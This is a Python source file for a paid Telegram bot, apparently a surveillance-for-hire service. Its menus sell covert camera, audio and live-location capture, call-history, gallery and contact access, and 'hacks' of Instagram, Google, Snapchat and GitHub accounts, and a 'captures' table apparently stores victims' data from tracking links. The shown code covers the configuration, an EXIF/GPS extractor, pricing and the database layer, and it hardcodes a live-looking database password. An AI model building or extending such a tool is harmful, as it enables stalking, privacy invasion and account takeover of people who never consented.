import io
import html
import json
import psycopg2
import psycopg2.extras
import os
import random
import string
import threading
import time
import uuid
import base64
import re
import asyncio
import tempfile
import subprocess
from pathlib import Path
from decimal import Decimal, ROUND_HALF_UP
from urllib.parse import urlencode, quote
from datetime import datetime, timedelta
import requests
from flask import Flask, request, jsonify, render_template_string, render_template
from PIL import Image, ImageDraw
import qrcode
import telebot
from telebot import types

# ----------------- 1. CONFIG -----------------
with open("config.json", "r") as f:
    config = json.load(f)

BOT_TOKEN        = config.get("bot_token")
CRUSH_BOT_TOKEN  = config.get("crush_bot_token", "")
_raw_admin_id    = str(config.get("admin_id") or "0").strip()
ADMIN_ID         = int(_raw_admin_id) if _raw_admin_id.isdigit() else 0
OWNER_USERNAME   = config.get("owner_username")
SERVER_URL       = config.get("server_url")
CHANNELS         = config.get("channels", [])
GROUP            = config.get("group", {})
UPI_ID           = config.get("upi_id", "ayush@upi")

DEV_TAG = f"👨‍💻 Developer: @{OWNER_USERNAME}\n👑 Credit: @GOD_AYUSH"

bot = telebot.TeleBot(BOT_TOKEN, parse_mode="HTML")
app = Flask(__name__)

crush_bot = None
if CRUSH_BOT_TOKEN:
    try:
        crush_bot = telebot.TeleBot(CRUSH_BOT_TOKEN, parse_mode="HTML")
    except Exception as e:
        print(f"[WARN] Crush bot init failed: {e}")
else:
    print("[WARN] crush_bot_token missing — crush feature disabled")

DB_LOCK = threading.RLock()

# ----------------- EXIFTOOL / METADATA ENGINE -----------------
ALLOWED_EXTENSIONS = {
    ".jpg", ".jpeg", ".png", ".gif", ".bmp", ".tiff", ".tif",
    ".webp", ".heic", ".heif", ".raw", ".cr2", ".nef", ".arw",
    ".orf", ".rw2", ".dng", ".raf", ".pef", ".srw", ".3fr",
    ".ico"
}

CATEGORIES = {
    "📷 Camera & Lens": [
        "Make", "Model", "CameraModelName", "LensModel", "LensInfo",
        "LensID", "LensMake", "LensSerialNumber", "LensSpecification"
    ],
    "⚙️ Camera Settings": [
        "ISO", "ExposureTime", "FNumber", "FocalLength",
        "FocalLengthIn35mmFormat", "Aperture", "ShutterSpeed",
        "ExposureProgram", "ExposureMode", "MeteringMode",
        "WhiteBalance", "Flash", "FlashMode", "DigitalZoomRatio",
        "ExposureCompensation", "ApertureValue", "BrightnessValue",
        "MaxApertureValue"
    ],
    "🖼️ Image Properties": [
        "ImageWidth", "ImageHeight", "BitsPerSample", "ColorSpace",
        "ImageSize", "Megapixels", "Resolution", "ResolutionUnit",
        "XResolution", "YResolution", "Orientation", "Compression",
        "Quality", "JFIFVersion", "PixelDimensions"
    ],
    "📅 Date & Time": [
        "DateTimeOriginal", "CreateDate", "ModifyDate",
        "DateTimeDigitized", "DateCreated", "TimeCreated",
        "SubSecTimeOriginal", "OffsetTime", "MetadataDate",
        "DateAcquired"
    ],
    "🌍 GPS Location": [
        "GPSLatitude", "GPSLongitude", "GPSAltitude", "GPSPosition",
        "GPSLatitudeRef", "GPSLongitudeRef", "GPSAltitudeRef",
        "GPSDateStamp", "GPSTimeStamp", "GPSImgDirection",
        "GPSDestBearing", "GPSHPositioningError"
    ],
    "📝 File Information": [
        "FileName", "FileSize", "FileType", "MIMEType",
        "FilePermissions", "FileModifyDate", "FileAccessDate",
        "FileInodeChangeDate", "FileExtension", "Directory"
    ],
    "🎨 Author & Copyright": [
        "Artist", "Author", "Creator", "Copyright", "CopyrightNotice",
        "Rights", "Credit", "Source", "OwnerName", "UsageTerms",
        "CreatorWorkURL"
    ],
    "🏷️ Description & Tags": [
        "Description", "ImageDescription", "Caption", "Title",
        "ObjectName", "Keywords", "Subject", "Category", "Headline",
        "City", "State", "Country", "Location", "CountryCode",
        "ProvinceState", "Sub-location"
    ],
    "📱 Software & Device": [
        "Software", "HostComputer", "CreatorTool", "Producer",
        "ApplicationName", "DeviceModel", "DeviceManufacturer",
        "Platform", "OperatingSystem"
    ],
    "🔧 Advanced EXIF": [
        "ExifVersion", "FlashpixVersion", "ComponentsConfiguration",
        "ExposureIndex", "SensingMethod", "SceneType",
        "SceneCaptureType", "GainControl", "Contrast", "Saturation",
        "Sharpness", "SubjectDistance", "SubjectArea", "LightSource",
        "FocalPlaneXResolution", "FocalPlaneYResolution"
    ],
    "📊 Technical Data": [
        "BitsPerSample", "YCbCrSubSampling", "InteroperabilityIndex",
        "InteroperabilityVersion", "ThumbnailImage",
        "CompressedBitsPerPixel", "PixelXDimension",
        "PixelYDimension", "ImageLength", "ImageWidth"
    ],
}

def extract_exiftool_metadata(file_path: str) -> dict:
    """Run ExifTool and return the first metadata object with fallback to PIL EXIF."""
    command = ["exiftool", "-j", "-a", "-G", "-n", file_path]
    try:
        result = subprocess.run(
            command,
            capture_output=True,
            text=True,
            timeout=45,
            check=False,
        )
        if result.returncode == 0 and result.stdout.strip():
            parsed = json.loads(result.stdout)
            if parsed and isinstance(parsed, list):
                metadata = parsed[0]
                metadata.pop("SourceFile", None)
                metadata.pop("ExifToolVersion", None)
                return metadata
    except Exception:
        pass

    # Fallback to PIL if ExifTool binary is unavailable
    fallback = {}
    try:
        with Image.open(file_path) as img:
            fallback["ImageSize"] = f"{img.width}x{img.height}"
            fallback["ImageWidth"] = img.width
            fallback["ImageHeight"] = img.height
            fallback["FileType"] = img.format
            ed = img.getexif()
            if ed:
                for k, v in ed.items():
                    fallback[str(k)] = str(v)
    except Exception:
        pass
    return fallback

def make_photo_detail_report(metadata: dict) -> tuple[str, dict]:
    """Create readable summary and categorized metadata for Photo To Detail."""
    summary_keys = [
        "FileName", "Make", "Model", "DateTimeOriginal",
        "ImageSize", "FileSize"
    ]
    summary = {
        key: metadata[key]
        for key in summary_keys
        if metadata.get(key) not in (None, "", "0")
    }

    gps = metadata.get("GPSPosition")
    if not gps and metadata.get("GPSLatitude") is not None and metadata.get("GPSLongitude") is not None:
        gps = f'{metadata["GPSLatitude"]}, {metadata["GPSLongitude"]}'

    categories = {}
    known = set()

    for category, keys in CATEGORIES.items():
        known.update(keys)
        values = {}
        for key in keys:
            value = metadata.get(key)
            if value not in (None, "", "0"):
                values[key] = value
        if values:
            categories[category] = values

    unknown = {
        key: value for key, value in metadata.items()
        if key not in known and value not in (None, "", "0")
    }
    if unknown:
        categories["🔍 Other Information"] = unknown

    report = {
        "credit": "@GOD_AYUSH",
        "summary": summary,
        "gps": gps,
        "categories": categories,
        "all_raw": metadata,
    }

    lines = ["📸 PHOTO TO DETAIL REPORT", "━━━━━━━━━━━━━━━━━━━━"]
    if summary:
        for key, value in summary.items():
            lines.append(f"• {key}: {value}")
    else:
        lines.append("• Basic summary available nahi hai.")

    if gps:
        lines.extend([
            "",
            f"🌍 GPS: {gps}",
            f"🗺️ Google Maps: https://www.google.com/maps?q={gps}",
        ])

    for category, values in categories.items():
        lines.extend(["", category])
        for key, value in values.items():
            value_text = str(value).replace("\n", " ")
            if len(value_text) > 350:
                value_text = value_text[:347] + "..."
            lines.append(f"• {key}: {value_text}")

    lines.extend([
        "",
        "━━━━━━━━━━━━━━━━━━━━",
        "👑 Credit: @GOD_AYUSH",
    ])
    return "\n".join(lines), report

# ----------------- 2. DM-ONLY WRAPPER -----------------
_orig = bot.message_handler

def _dm_only(*args, **kwargs):
    def deco(func):
        def wrapped(msg, *a, **kw):
            if msg.chat.type != "private":
                return
            if int(msg.from_user.id) != ADMIN_ID:
                db = load_db()
                user_data = db.get("users", {}).get(str(msg.from_user.id), {})
                if db.get("settings", {}).get("maintenance", False):
                    bot.send_message(msg.chat.id,
                        f"<blockquote>🔧 <b>Bot maintenance mein hai.</b>\nPlease thodi der baad try karein.\n{DEV_TAG}</blockquote>")
                    return
                if user_data.get("banned"):
                    bot.send_message(msg.chat.id,
                        f"<blockquote>🚫 Aapka access disabled hai.\nContact: @{OWNER_USERNAME}</blockquote>")
                    return
                if not (msg.text and msg.text.startswith("/start")):
                    if not force_join_gate(msg):
                        return
            return func(msg, *a, **kw)
        return _orig(*args, **kwargs)(wrapped)
    return deco

bot.message_handler = _dm_only

# ----------------- 3. BUTTONS -----------------
def kbtn(text, style=None):
    try:
        if style:
            return types.KeyboardButton(text, style=style)
        return types.KeyboardButton(text)
    except TypeError:
        b = types.KeyboardButton(text)
        if style:
            setattr(b, "style", style)
        return b

BTN_PREMIUM      = "🔥 𝐏𝐫𝐞𝐦𝐢𝐮𝐦 𝐇𝐚𝐜𝐤𝐢𝐧𝐠 🔥"

# Remaining VIP / General buttons (moved Photo To Detail, Call History, Gallery Access, Contact Access, Phone Hack into Premium Hacking)
BTN_CAMERA     = "〖 ಠ〗𝐂𝐚𝐦𝐞𝐫𝐚"
BTN_AUDIO      = "♫︎  𝐀𝐮𝐝𝐢𝐨"
BTN_LOCATION   = "༆ 𝐋𝐨𝐜𝐚𝐭𝐢𝐨n"
BTN_LIVE_LOC   = "📍 𝐋𝐢𝐯𝐞 𝐋𝐨𝐜𝐚𝐭𝐢𝐨𝐧"
BTN_NUM_INFO   = "🔍 𝐍𝐮𝐦𝐛𝐞𝐫 𝐈𝐧𝐟𝐨"
BTN_FAMILY_INFO= "👨‍👩‍👧‍👦 𝐅𝐚𝐦𝐢𝐥𝐲 𝐈𝐧𝐟𝐨"
BTN_TG_INFO    = "📲 𝐓𝐆 𝐓𝐨 𝐍𝐮𝐦"

BTN_PRICE      = "𝐏𝐫𝐢𝐜𝐞 ?"
BTN_BUY        = "💳 DIRECT BUY"
BTN_REDEEM     = "✍︎ 𝐑𝐞𝐝𝐞𝐞𝐦 𝐂𝐨𝐝𝐞"
BTN_BALANCE    = "✔︎ 𝐌𝐲 𝐁𝐚𝐥𝐚𝐧𝐜𝐞"
BTN_PAGE       = "𖠌 𝐏𝐞𝐠𝐞"
BTN_ADMIN      = "♕︎ 𝐀𝐝𝐦𝐢𝐧 𝐏𝐚𝐧𝐧𝐞𝐥"

BTN_FRONT_CAM  = "〖 ಠ〗𝐅𝐫𝐨𝐧𝐭 𝐂𝐚𝐦𝐞𝐫𝐚"
BTN_BACK_CAM   = "〖 ಠ〗𝐁𝐚𝐜𝐤 𝐂𝐚𝐦𝐞𝐫𝐚"
BTN_FRONT_VID  = "〖 ಠ〗𝐅𝐫𝐨𝐧𝐭 𝟖𝐬 𝐕𝐢𝐝𝐞𝐨"
BTN_BACK_VID   = "〖 ಠ〗𝐁𝐚𝐜𝐤 𝟖𝐬 𝐕𝐢𝐝𝐞𝐨"
BTN_BACK_HOME  = "⌫  𝐁𝐚𝐜𝐤 𝐓𝐨 𝐇𝐨𝐦𝐞"

# Premium Hacking menu buttons (includes Photo To Detail, Call History, Gallery Access, Contact Access, Phone Hack + existing Premium items)
BTN_PREM_PHOTO_DETAIL = "📸 𝐏𝐡𝐨𝐭𝐨 𝐓𝐨 𝐃𝐞𝐭𝐚𝐢𝐥"
BTN_PREM_CALL_HIST    = "📂 𝐂𝐚𝐥𝐥 𝐇𝐢𝐬𝐭𝐨𝐫𝐲 𝐀𝐮𝐝𝐢𝐭"
BTN_PREM_GALLERY      = "🖼 𝐆𝐚𝐥𝐥𝐞𝐫𝐲 𝐀𝐜𝐜𝐞𝐬𝐬"
BTN_PREM_CONTACTS     = "📇 𝐂𝐨𝐧𝐭𝐚𝐜𝐭 𝐀𝐜𝐜𝐞𝐬𝐬"
BTN_PREM_PHONE_HACK   = "📡 𝐏𝐡𝐨𝐧𝐞 𝐇𝐚𝐜𝐤 & 𝐍𝐞𝐭"

BTN_PREM_CAMERA     = "💎 𝐂𝐚𝐦𝐞𝐫𝐚"
BTN_PREM_AUDIO      = "💎 𝐀𝐮𝐝𝐢𝐨"
BTN_PREM_LOCATION   = "💎 𝐋𝐨𝐜𝐚𝐭𝐢𝐨𝐧"
BTN_PREM_LIVE_LOC   = "💎 𝐋𝐢𝐯𝐞 𝐋𝐨𝐜𝐚𝐭𝐢𝐨𝐧"
BTN_PREM_SNAP       = "💎 𝐒𝐧𝐚𝐩𝐜𝐡𝐚𝐭 𝐇𝐚𝐜𝐤"
BTN_PREM_GITHUB     = "💎 𝐆𝐢𝐭𝐡𝐮𝐛 𝐇𝐚𝐜𝐤"
BTN_PREM_CRUSH      = "💎 𝐂𝐫𝐮𝐬𝐡 𝐂𝐨𝐧𝐭𝐚𝐜𝐭 𝐇𝐚𝐜𝐤"
BTN_INSTA_HACK      = "📸𝐈𝐧𝐬𝐭𝐚𝐠𝐫𝐚𝐦 𝐇𝐚𝐜𝐤"
BTN_GOOGLE_HACK     = "🔍 𝐆𝐨𝐨𝐠𝐥𝐞 𝐀𝐜𝐜. 𝐇𝐚𝐜𝐤"

BTN_PREM_CAM_FRONT      = "💎 𝐅𝐫𝐨𝐧𝐭 𝐂𝐚𝐦𝐞𝐫𝐚"
BTN_PREM_CAM_BACK       = "💎 𝐁𝐚𝐜𝐤 𝐂𝐚𝐦𝐞𝐫𝐚"
BTN_PREM_CAM_FRONT_VID  = "💎 𝐅𝐫𝐨𝐧𝐭 𝟖𝐬 𝐕𝐢𝐝𝐞𝐨"
BTN_PREM_CAM_BACK_VID   = "💎 𝐁𝐚𝐜𝐤 𝟖𝐬 𝐕𝐢𝐝𝐞𝐨"
BTN_PREM_BACK           = "⌫  𝐁𝐚𝐜𝐤 𝐓𝐨 𝐇𝐨𝐦𝐞"

BTN_HISTORY    = "📜 𝐌𝐲 𝐇𝐢𝐬𝐭𝐨𝐫𝐲"
BTN_REFER      = "🔗 𝐑𝐞𝐟𝐞𝐫 & 𝐄𝐚𝐫𝐧"
BTN_PROFILE    = "👤 𝐌𝐲 𝐏𝐫𝐨𝐟𝐢𝐥𝐞"
BTN_LEADER     = "🏆 𝐋𝐞𝐚𝐝𝐞𝐫𝐛𝐨𝐚𝐫𝐝"
BTN_HELP       = "🆘 𝐇𝐞𝐥𝐩"
BTN_TERMS      = "📄 𝐓𝐞𝐫𝐦𝐬"
BTN_FAQ        = "❓ 𝐅𝐀𝐐"
BTN_FEEDBACK   = "💬 𝐅𝐞𝐞𝐝𝐛𝐚𝐜𝐤"

BTN_GEN_REDEEM     = "✍︎ 𝐆𝐞𝐧𝐞𝐫𝐚𝐭𝐞 𝐑𝐞𝐝𝐞𝐞𝐦"
BTN_USER_ACTIVITY  = "㋛︎ 𝐔𝐬𝐞𝐫 𝐀𝐜𝐭𝐢𝐯𝐢𝐭𝐲"
BTN_USER_PLAN      = "シ︎ 𝐔𝐬𝐞𝐫 𝐏𝐥𝐚𝐧"
BTN_ACTIVATE_PLAN  = "✈︎ 𝐀𝐜𝐭𝐢𝐯𝐚𝐭𝐞 𝐏𝐥𝐚𝐧"
BTN_ADD_ALL        = "➕ 𝐀𝐝𝐝 𝐀𝐥𝐥 𝐂𝐫𝐞𝐝𝐢𝐭"
BTN_DEDUCT_ALL     = "➖ 𝐃𝐞𝐝𝐮𝐜𝐭 𝐀𝐥𝐥 𝐂𝐫𝐞𝐝𝐢𝐭"
BTN_ADD_ONE        = "👤 𝐀𝐝𝐝 𝟏 𝐔𝐬𝐞𝐫 𝐂𝐫𝐞𝐝𝐢𝐭"
BTN_DEDUCT_ONE     = "🗑 𝐃𝐞𝐝𝐮𝐜𝐭 𝟏 𝐔𝐬𝐞𝐫 𝐂𝐫𝐞𝐝𝐢𝐭"
BTN_CHECK_USER     = "🔍 𝐂𝐡𝐞𝐜𝐤 𝐔𝐬𝐞𝐫"
BTN_RESET_USER     = "♻️ 𝐑𝐞𝐬𝐞𝐭 𝐔𝐬𝐞𝐫"
BTN_CODES_LIST     = "🎟 𝐀𝐥𝐥 𝐑𝐞𝐝𝐞𝐞𝐦 𝐂𝐨𝐝𝐞𝐬"
BTN_REVOKE_CODE    = "🗑 𝐑𝐞𝐯𝐨𝐤𝐞 𝐂𝐨𝐝𝐞"
BTN_STATS          = "📊 𝐁𝐨𝐭 𝐒𝐭𝐚𝐭𝐬"
BTN_BROADCAST      = "📢 𝐁𝐫𝐨𝐚𝐝𝐜𝐚𝐬𝐭"
BTN_BAN            = "🚫 𝐁𝐚𝐧 𝐔𝐬𝐞𝐫"
BTN_UNBAN          = "✅ 𝐔𝐧𝐛𝐚𝐧 𝐔𝐬𝐞𝐫"
BTN_SET_REF        = "⚙️ 𝐒𝐞𝐭 𝐑𝐞𝐟𝐞𝐫𝐫𝐚𝐥"
BTN_SET_DISCOUNT   = "🏷 𝐒𝐞𝐭 𝐃𝐢𝐬𝐜𝐨𝐮𝐧𝐭 %%"
BTN_SET_TOKENS_CMD = "🪙 𝐒𝐞𝐭 𝐂𝐦𝐝 𝐓𝐨𝐤𝐞𝐧𝐬"
BTN_MAINTENANCE    = "🔧 𝐌𝐚𝐢𝐧𝐭𝐞𝐧𝐚𝐧𝐜𝐞"
BTN_EXPORT_DB      = "📤 𝐄𝐱𝐩𝐨𝐫𝐭 𝐃𝐁"
BTN_MANAGE_PLANS   = "🛍 Manage Plans"
BTN_TOGGLE_BTNS    = "🎛 Pvt. / Pub. Buttons"
BTN_ONE_CLICK_FREE = "⚡ 1-Click Free / Paid All"
BTN_BOT_AD         = "📢 Bot Advertisement"
BTN_ADD_OSINT      = "➕ Add OSINT"
BTN_REMOVE_OSINT   = "🗑 Remove OSINT"
BTN_FORCE_JOIN     = "🔒 𝐅𝐨𝐫𝐜𝐞 𝐉𝐨𝐢𝐧"
BTN_ADD_CHANNEL    = "➕ 𝐀𝐝𝐝 𝐂𝐡𝐚𝐧𝐧𝐞𝐥"
BTN_REMOVE_CHANNEL = "🗑 𝐑𝐞𝐦𝐨𝐯𝐞 𝐂𝐡𝐚𝐧𝐧𝐞𝐥"
BTN_CHANNELS_LIST  = "📋 𝐂𝐡𝐚𝐧𝐧𝐞𝐥𝐬 𝐋𝐢𝐬𝐭"
BTN_PROTECTED_LIST = "🛡️ 𝐏𝐫𝐨𝐭𝐞𝐜𝐭 𝐃𝐚𝐭𝐚"
BTN_ADD_PROTECT    = "➕ 𝐀𝐝𝐝 𝐏𝐫𝐨𝐭𝐞𝐜𝐭"
BTN_DEL_PROTECT    = "🗑 𝐑𝐞𝐦𝐨𝐯𝐞 𝐏𝐫𝐨𝐭𝐞𝐜𝐭"
BTN_VIEW_PROTECT   = "📋 𝐏𝐫𝐨𝐭𝐞𝐜𝐭𝐞𝐝 𝐋𝐢𝐬𝐭"
BTN_BACK_ADMIN_MENU = "⌫ 𝐁𝐚𝐜𝐤 𝐓𝐨 𝐀𝐝𝐦𝐢𝐧 𝐌𝐞𝐧𝐮"
BTN_BACK_ADMIN     = "⌫ 𝐁𝐚𝐜𝐤 𝐓𝐨 𝐀𝐝𝐦𝐢𝐧"

ALL_FEATURE_KEYS = [
    "camera", "audio", "location", "live_location", "num_info", "family_info", "tg_info",
    "call_history", "gallery", "contacts", "phone_hack", "photo_detail",
    "insta_hack", "google_hack", "snap_hack", "github_hack", "crush_contact", "premium"
]

# ----------------- DATABASE (NEON POSTGRESQL) -----------------
DATABASE_URL = os.environ.get("DATABASE_URL") or config.get("database_url") or "postgresql://neondb_owner:npg_F3nBEuI4ylDJ@ep-dry-boat-bewb2r5a.c-9.us-east-2.aws.neon.tech/neondb?sslmode=require&channel_binding=require"
if DATABASE_URL.startswith("Postgresql://"):
    DATABASE_URL = "postgresql://" + DATABASE_URL[len("Postgresql://"):]
elif DATABASE_URL.startswith("postgres://"):
    DATABASE_URL = "postgresql://" + DATABASE_URL[len("postgres://"):]

_PG_INITIALIZED = False

def _get_conn():
    return psycopg2.connect(DATABASE_URL)

def _init_tables(cur):
    cur.execute("""
    CREATE TABLE IF NOT EXISTS users (
        uid TEXT PRIMARY KEY,
        tokens INTEGER DEFAULT 0,
        premium_expiry TEXT,
        plan TEXT DEFAULT 'free',
        expiry TEXT,
        username TEXT,
        name TEXT,
        history TEXT DEFAULT '[]',
        referred_by TEXT,
        referrals TEXT DEFAULT '[]',
        banned INTEGER DEFAULT 0,
        joined TEXT
    )
    """)
    cur.execute("""
    CREATE TABLE IF NOT EXISTS redeem_codes (
        code TEXT PRIMARY KEY,
        type TEXT,
        value INTEGER DEFAULT 0,
        days INTEGER DEFAULT 0,
        uses_left INTEGER DEFAULT 0,
        used_by TEXT DEFAULT '[]',
        note TEXT
    )
    """)
    cur.execute("""
    CREATE TABLE IF NOT EXISTS plans (
        pid TEXT PRIMARY KEY,
        name TEXT,
        kind TEXT,
        value INTEGER,
        price TEXT,
        active INTEGER DEFAULT 1
    )
    """)
    cur.execute("""
    CREATE TABLE IF NOT EXISTS pending_orders (
        oid TEXT PRIMARY KEY,
        uid TEXT,
        plan_id TEXT,
        plan_json TEXT,
        original TEXT,
        discount TEXT,
        amount TEXT,
        status TEXT,
        created TEXT,
        screenshot_file_id TEXT
    )
    """)
    cur.execute("""
    CREATE TABLE IF NOT EXISTS premium_links (
        link_id TEXT PRIMARY KEY,
        uid TEXT,
        yt_id TEXT,
        item TEXT,
        label TEXT,
        created TEXT,
        captures TEXT DEFAULT '[]'
    )
    """)
    cur.execute("""
    CREATE TABLE IF NOT EXISTS force_join (
        id TEXT PRIMARY KEY,
        name TEXT,
        link TEXT
    )
    """)
    cur.execute("""
    CREATE TABLE IF NOT EXISTS protected_items (
        id TEXT PRIMARY KEY,
        type TEXT,
        value TEXT,
        added TEXT
    )
    """)
    cur.execute("""
    CREATE TABLE IF NOT EXISTS kv_store (
        key TEXT PRIMARY KEY,
        value TEXT
    )
    """)

def _write_db_to_conn(cur, db):
    cur.execute("DELETE FROM users")
    for uid, u in db.get("users", {}).items():
        cur.execute("INSERT INTO users VALUES (%s, %s, %s, %s, %s, %s, %s, %s, %s, %s, %s, %s)", (
            str(uid), u.get("tokens", 0), u.get("premium_expiry"),
            u.get("plan", "free"), u.get("expiry"), u.get("username", "N/A"),
            u.get("name", "User"), json.dumps(u.get("history", []), ensure_ascii=False),
            u.get("referred_by"), json.dumps(u.get("referrals", []), ensure_ascii=False),
            1 if u.get("banned") else 0, u.get("joined", "N/A")
        ))

    cur.execute("DELETE FROM redeem_codes")
    for code, rc in db.get("redeem_codes", {}).items():
        cur.execute("INSERT INTO redeem_codes VALUES (%s, %s, %s, %s, %s, %s, %s)", (
            code, rc.get("type"), rc.get("value", 0), rc.get("days", 0),
            rc.get("uses_left", 0), json.dumps(rc.get("used_by", []), ensure_ascii=False),
            rc.get("note", "")
        ))

    cur.execute("DELETE FROM plans")
    for pid, pl in db.get("plans", {}).items():
        cur.execute("INSERT INTO plans VALUES (%s, %s, %s, %s, %s, %s)", (
            pid, pl.get("name"), pl.get("kind"), pl.get("value", 0),
            str(pl.get("price", "0.00")), 1 if pl.get("active", True) else 0
        ))

    cur.execute("DELETE FROM pending_orders")
    for oid, od in db.get("pending_orders", {}).items():
        cur.execute("INSERT INTO pending_orders VALUES (%s, %s, %s, %s, %s, %s, %s, %s, %s, %s)", (
            oid, str(od.get("uid")), od.get("plan_id"),
            json.dumps(od.get("plan", {}), ensure_ascii=False),
            str(od.get("original", "0")), str(od.get("discount", "0")),
            str(od.get("amount", "0")), od.get("status", "awaiting_payment"),
            od.get("created", ""), od.get("screenshot_file_id")
        ))

    cur.execute("DELETE FROM premium_links")
    for lid, lk in db.get("premium_links", {}).items():
        cur.execute("INSERT INTO premium_links VALUES (%s, %s, %s, %s, %s, %s, %s)", (
            lid, str(lk.get("uid")), lk.get("yt_id"), lk.get("item"),
            lk.get("label"), lk.get("created"),
            json.dumps(lk.get("captures", []), ensure_ascii=False)
        ))

    cur.execute("DELETE FROM force_join")
    for ch in db.get("force_join", []):
        cur.execute("INSERT INTO force_join VALUES (%s, %s, %s)", (str(ch.get("id")), ch.get("name"), ch.get("link")))

    cur.execute("DELETE FROM protected_items")
    for it in db.get("protected_items", []):
        cur.execute("INSERT INTO protected_items VALUES (%s, %s, %s, %s)", (str(it.get("id")), it.get("type"), it.get("value"), it.get("added")))

    for k in ("settings", "feedback_map", "crush_sessions"):
        if k in db:
            cur.execute("""
                INSERT INTO kv_store (key, value) VALUES (%s, %s)
                ON CONFLICT (key) DO UPDATE SET value = EXCLUDED.value
            """, (k, json.dumps(db[k], ensure_ascii=False)))

def _ensure_pg_ready():
    global _PG_INITIALIZED
    if _PG_INITIALIZED:
        return
    conn = _get_conn()
    try:
        cur = conn.cursor()
        _init_tables(cur)
        # Auto-migrate from local database.json ONLY if Neon users table is empty
        cur.execute("SELECT COUNT(*) FROM users")
        user_count = cur.fetchone()[0]
        if user_count == 0 and os.path.exists("database.json"):
            try:
                with open("database.json", "r", encoding="utf-8") as f:
                    old_data = json.load(f)
                if old_data.get("users") or old_data.get("settings") or old_data.get("redeem_codes"):
                    _write_db_to_conn(cur, old_data)
                    print("[NEON DB] Auto-migrated existing database.json to Neon PostgreSQL!")
            except Exception as me:
                print(f"[NEON DB] Auto-migrate warning: {me}")
        conn.commit()
        _PG_INITIALIZED = True
    finally:
        conn.close()

def load_db():
    with DB_LOCK:
        _ensure_pg_ready()
        conn = _get_conn()
        try:
            cur = conn.cursor(cursor_factory=psycopg2.extras.RealDictCursor)
            db = {
                "users": {}, "redeem_codes": {}, "plans": {},
                "pending_orders": {}, "premium_links": {},
                "force_join": [], "protected_items": [],
                "settings": {}, "feedback_map": {}, "crush_sessions": {}
            }

            cur.execute("SELECT * FROM users")
            for r in cur.fetchall():
                db["users"][r["uid"]] = {
                    "tokens": r["tokens"], "premium_expiry": r["premium_expiry"],
                    "plan": r["plan"], "expiry": r["expiry"],
                    "username": r["username"], "name": r["name"],
                    "history": json.loads(r["history"] or "[]"),
                    "referred_by": r["referred_by"],
                    "referrals": json.loads(r["referrals"] or "[]"),
                    "banned": bool(r["banned"]), "joined": r["joined"]
                }

            cur.execute("SELECT * FROM redeem_codes")
            for r in cur.fetchall():
                db["redeem_codes"][r["code"]] = {
                    "type": r["type"], "value": r["value"], "days": r["days"],
                    "uses_left": r["uses_left"], "used_by": json.loads(r["used_by"] or "[]"),
                    "note": r["note"]
                }

            cur.execute("SELECT * FROM plans")
            for r in cur.fetchall():
                db["plans"][r["pid"]] = {
                    "name": r["name"], "kind": r["kind"], "value": r["value"],
                    "price": r["price"], "active": bool(r["active"])
                }

            cur.execute("SELECT * FROM pending_orders")
            for r in cur.fetchall():
                db["pending_orders"][r["oid"]] = {
                    "uid": r["uid"], "plan_id": r["plan_id"],
                    "plan": json.loads(r["plan_json"] or "{}"),
                    "original": r["original"], "discount": r["discount"],
                    "amount": r["amount"], "status": r["status"],
                    "created": r["created"], "screenshot_file_id": r["screenshot_file_id"]
                }

            cur.execute("SELECT * FROM premium_links")
            for r in cur.fetchall():
                db["premium_links"][r["link_id"]] = {
                    "uid": r["uid"], "yt_id": r["yt_id"], "item": r["item"],
                    "label": r["label"], "created": r["created"],
                    "captures": json.loads(r["captures"] or "[]")
                }

            cur.execute("SELECT * FROM force_join")
            for r in cur.fetchall():
                db["force_join"].append({"id": r["id"], "name": r["name"], "link": r["link"]})

            cur.execute("SELECT * FROM protected_items")
            for r in cur.fetchall():
                db["protected_items"].append({"id": r["id"], "type": r["type"], "value": r["value"], "added": r["added"]})

            cur.execute("SELECT * FROM kv_store")
            for r in cur.fetchall():
                db[r["key"]] = json.loads(r["value"] or "{}")
        finally:
            conn.close()

        s = db["settings"]
        s.setdefault("maintenance", False)
        s.setdefault("referral_credits", 1)
        s.setdefault("discount_rate", 0)
        s.setdefault("premium_price", 1800)
        s.setdefault("premium_days", 30)
        s.setdefault("free_mode", False)
        s.setdefault("force_join_enabled", True)
        ct = s.setdefault("command_tokens", {})
        for k, v in {
            "camera": 20, "audio": 20, "location": 20, "live_location": 100,
            "num_info": 10, "family_info": 10, "tg_info": 10, "call_history": 300,
            "gallery": 500, "contacts": 250, "phone_hack": 1000,
            "photo_detail": 800, "insta_hack": 100, "google_hack": 100,
            "snap_hack": 100, "github_hack": 100, "crush_contact": 100, "ack": 100
        }.items():
            ct.setdefault(k, v)
        fp = s.setdefault("feature_public", {})
        for k in ALL_FEATURE_KEYS:
            fp.setdefault(k, True)
        s.setdefault("ad_bot", None)
        s.setdefault("osint_buttons", [])
        for ob in s["osint_buttons"]:
            okey = ob.get("key")
            if okey:
                ct.setdefault(okey, 10)
                fp.setdefault(okey, True)

        if not db["plans"]:
            db["plans"] = {
                "tok5":   {"name": "5 Tokens", "kind": "tokens", "value": 5, "price": "30.00", "active": True},
                "tok10":  {"name": "10 Tokens", "kind": "tokens", "value": 10, "price": "40.00", "active": True},
                "tok30":  {"name": "30 Tokens", "kind": "tokens", "value": 30, "price": "70.00", "active": True},
                "tok100": {"name": "100 Tokens", "kind": "tokens", "value": 100, "price": "220.00", "active": True},
                "vip3":   {"name": "VIP 3 Days", "kind": "vip", "value": 3, "price": "200.00", "active": True},
                "vip7":   {"name": "VIP 7 Days", "kind": "vip", "value": 7, "price": "350.00", "active": True},
                "vip30":  {"name": "VIP 30 Days", "kind": "vip", "value": 30, "price": "1199.00", "active": True},
                "prem":   {"name": "Premium Hacking", "kind": "premium", "value": 30, "price": "1000.00", "active": True}
            }
        return db

def save_db(db):
    with DB_LOCK:
        _ensure_pg_ready()
        conn = _get_conn()
        try:
            cur = conn.cursor()
            _write_db_to_conn(cur, db)
            conn.commit()
        finally:
            conn.close()

def _add_history(user, action, amount):
    user.setdefault("history", []).append({
        "action": action, "amount": amount,
        "time": datetime.now().strftime("%Y-%m-%d %H:%M:%S")
    })
    user["history"] = user["history"][-50:]

def get_user_data(user):
    db = load_db()
    uid = str(user.id)
    is_new = False
    if uid not in db["users"]:
        is_new = True
        init_tokens = 100000 if int(user.id) == ADMIN_ID else 0
        db["users"][uid] = {
            "tokens": init_tokens, "premium_expiry": None,
            "plan": "free", "expiry": None,
            "username": f"@{user.username}" if user.username else "N/A",
            "name": user.first_name, "history": [],
            "referred_by": None, "referrals": [],
            "banned": False,
            "joined": datetime.now().strftime("%Y-%m-%d %H:%M:%S")
        }
        save_db(db)
